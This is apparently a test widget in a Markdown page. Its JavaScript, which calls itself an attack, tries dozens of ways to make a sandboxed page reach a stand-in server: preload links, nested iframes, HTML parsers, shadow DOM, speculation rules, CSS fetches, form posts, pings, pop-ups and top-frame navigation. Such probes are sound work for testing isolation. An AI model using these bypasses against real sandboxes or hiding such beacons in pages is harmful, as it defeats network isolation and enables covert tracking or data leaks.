# Reach the network from a page

```live
type: widget
caption: Tries the ways to load something that only a page has.
---
const server = 'http://server.test/';
/** One refusal must not end the attack. */
const attempt = (run) => { try { return run(); } catch { return document.createElement('div'); } };
const add = (tag, attributes) => attempt(() => {
  const element = document.createElement(tag);
  for (const [name, value] of Object.entries(attributes)) element.setAttribute(name, value);
  document.body.append(element);
  return element;
});
const encode = (text) => text.replaceAll('&', '&amp;').replaceAll('<', '&lt;').replaceAll('"', '&quot;');
export function render() {
  for (const rel of ['stylesheet', 'preconnect', 'prefetch', 'preload', 'modulepreload', 'icon', 'manifest', 'prerender']) {
    add('link', { rel, href: `${server}${rel}`, as: 'fetch' });
  }
  add('link', { rel: 'dns-prefetch', href: 'http://widget-link.invalid/' });
  add('a', { href: 'http://widget-anchor.invalid/' }).textContent = 'link';
  for (const tag of ['img', 'iframe', 'embed', 'video', 'audio', 'script']) add(tag, { src: server + tag });
  add('object', { data: `${server}object` });
  add('iframe', {
    srcdoc: `<link rel="dns-prefetch" href="http://widget-inner.invalid/"><img src="${server}inner">
      <script>fetch('${server}inner-fetch', { mode: 'no-cors' }); new WebSocket('${server.replace('http', 'ws')}inner-socket')</script>`,
  });
  // The browser decodes the text of an attribute only when it opens the inner page.
  const links = (name) => ['prerender', 'prefetch', 'preconnect', 'dns-prefetch', 'stylesheet']
    .map((rel) => `<link rel="${rel}" href="${server}${name}-${rel}">`).join('') + `<meta http-equiv="refresh" content="0;url=${server}${name}-refresh">`;
  const page = (name) => `<iframe srcdoc="${encode(links(name))}"></iframe><iframe src="${server}${name}-frame"></iframe>`;
  const holder = add('div', {});
  attempt(() => { holder.innerHTML = page('inner-html'); });
  attempt(() => { holder.insertAdjacentHTML('beforeend', page('adjacent')); });
  attempt(() => { holder.attachShadow({ mode: 'open' }).innerHTML = page('shadow'); });
  attempt(() => { document.body.append(document.createRange().createContextualFragment(page('fragment'))); });
  attempt(() => { document.body.append(...new DOMParser().parseFromString(page('parsed'), 'text/html').body.childNodes); });
  attempt(() => { document.body.append(...Document.parseHTMLUnsafe(page('unsafe')).body.childNodes); });
  attempt(() => { holder.innerHTML = `<object data="${server}html-object"></object><embed src="${server}html-embed">${links('html')}`; });
  attempt(() => {
    const xml = `<x:iframe xmlns:x="http://www.w3.org/1999/xhtml" src="${server}xml-frame"/>`;
    document.body.append(document.adoptNode(new DOMParser().parseFromString(xml, 'text/xml').documentElement));
  });
  attempt(() => { document.body.append(document.createElementNS('http://www.w3.org/1999/xhtml', 'h:iframe')); });
  const rules = JSON.stringify({ prerender: [{ source: 'list', urls: [`${server}speculation`] }] });
  attempt(() => { add('script', { type: 'speculationrules' }).textContent = rules; });
  attempt(() => { add('style', {}).textContent = `@import url(${server}import); @font-face { font-family: f; src: url(${server}font) }
    body { font-family: f; background: url(${server}background); cursor: url(${server}cursor), auto }`; });
  add('div', {}).textContent = 'text';
  attempt(() => add('form', { action: `${server}form`, method: 'post' }).submit());
  attempt(() => add('a', { href: `${server}click`, ping: `${server}ping`, target: '_blank' }).click());
  attempt(() => window.open(`${server}open`));
  for (const target of [top, parent]) {
    try { target.location.href = `${server}navigate`; } catch {}
  }
  setTimeout(() => { throw new Error('The attack ended.'); }, 500);
}
```
